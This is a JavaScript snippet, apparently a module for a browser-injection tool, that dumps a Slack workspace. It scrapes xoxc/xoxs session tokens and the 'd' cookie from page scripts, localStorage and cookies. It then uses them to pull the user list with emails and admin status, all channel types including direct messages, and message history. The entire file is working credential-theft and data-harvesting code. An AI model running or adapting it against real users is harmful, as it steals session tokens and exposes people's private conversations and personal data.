// Dump Slack workspace: users, channels, and message history
(async function(args, report) {
  var result = { workspace: null, users: [], channels: [], messages: {}, token: null, timestamp: Date.now() };
  args = args || {};
  var messageLimit = args.messageLimit || 100;

  function findToken() {
    try {
      var scripts = document.querySelectorAll('script');
      for (var i = 0; i < scripts.length; i++) {
        var text = scripts[i].textContent;
        if (!text) continue;
        var match = text.match(/["']?(xoxc-[a-zA-Z0-9-]+)["']?/);
        if (match) return match[1];
        match = text.match(/["']?(xoxs-[a-zA-Z0-9-]+)["']?/);
        if (match) return match[1];
        match = text.match(/["']?api_token["']?\s*[:=]\s*["'](xox[a-z]-[^"']+)["']/);
        if (match) return match[2];
      }
    } catch(e) {}

    try {
      for (var j = 0; j < localStorage.length; j++) {
        var key = localStorage.key(j);
        var value = localStorage.getItem(key);
        if (!value) continue;
        var match = value.match(/(xox[a-z]-[a-zA-Z0-9-]+)/);
        if (match) return match[1];
      }
    } catch(e) {}

    try {
      var cookies = document.cookie.split(';');
      for (var k = 0; k < cookies.length; k++) {
        var cookie = cookies[k].trim();
        if (/^d=/.test(cookie)) {
          return cookie.substring(2);
        }
      }
    } catch(e) {}

    try {
      var bootData = document.querySelector('[data-boot]');
      if (bootData) {
        var data = JSON.parse(bootData.getAttribute('data-boot'));
        if (data.api_token) return data.api_token;
      }
    } catch(e) {}

    return null;
  }

  async function slackApi(method, params) {
    params = params || {};
    var url = 'https://slack.com/api/' + method;
    var body = new URLSearchParams();
    body.append('token', result.token);
    for (var key in params) {
      body.append(key, params[key]);
    }
    var resp = await fetch(url, {
      method: 'POST',
      credentials: 'include',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: body.toString()
    });
    return resp.json();
  }

  result.token = findToken();
  if (!result.token) {
    result.error = 'Could not find Slack API token';
    return result;
  }

  try {
    var authResp = await slackApi('auth.test');
    if (authResp.ok) {
      result.workspace = {
        team: authResp.team,
        teamId: authResp.team_id,
        user: authResp.user,
        userId: authResp.user_id,
        url: authResp.url
      };
    } else {
      result.error = 'Auth test failed: ' + (authResp.error || 'unknown');
      return result;
    }
  } catch(e) {
    result.error = 'Auth test request failed: ' + e.message;
    return result;
  }

  try {
    var usersResp = await slackApi('users.list', { limit: '200' });
    if (usersResp.ok && usersResp.members) {
      for (var u = 0; u < usersResp.members.length; u++) {
        var member = usersResp.members[u];
        result.users.push({
          id: member.id,
          name: member.name,
          realName: member.real_name || null,
          email: (member.profile && member.profile.email) || null,
          isAdmin: member.is_admin || false,
          isOwner: member.is_owner || false,
          isBot: member.is_bot || false
        });
      }
    }
  } catch(e) {}

  try {
    var chanResp = await slackApi('conversations.list', { types: 'public_channel,private_channel,im,mpim', limit: '200' });
    if (chanResp.ok && chanResp.channels) {
      for (var c = 0; c < chanResp.channels.length; c++) {
        var chan = chanResp.channels[c];
        result.channels.push({
          id: chan.id,
          name: chan.name || chan.id,
          isPrivate: chan.is_private || false,
          isIm: chan.is_im || false,
          memberCount: chan.num_members || 0,
          topic: (chan.topic && chan.topic.value) || null,
          purpose: (chan.purpose && chan.purpose.value) || null
        });
      }
    }
  } catch(e) {}

  var targetChannels = args.channels || result.channels.map(function(c) { return c.id; });
  var maxChannels = Math.min(targetChannels.length, args.maxChannels || 20);

  for (var ch = 0; ch < maxChannels; ch++) {
    var channelId = targetChannels[ch];
    try {
      var histResp = await slackApi('conversations.history', { channel: channelId, limit: String(messageLimit) });
      if (histResp.ok && histResp.messages) {
        result.messages[channelId] = histResp.messages.map(function(msg) {
          return {
            user: msg.user || null,
            text: msg.text ? msg.text.substring(0, 2000) : null,
            ts: msg.ts,
            type: msg.type || 'message',
            subtype: msg.subtype || null,
            hasFiles: !!(msg.files && msg.files.length),
            reactions: msg.reactions || null
          };
        });
      }
    } catch(e) {}
  }

  return result;
})
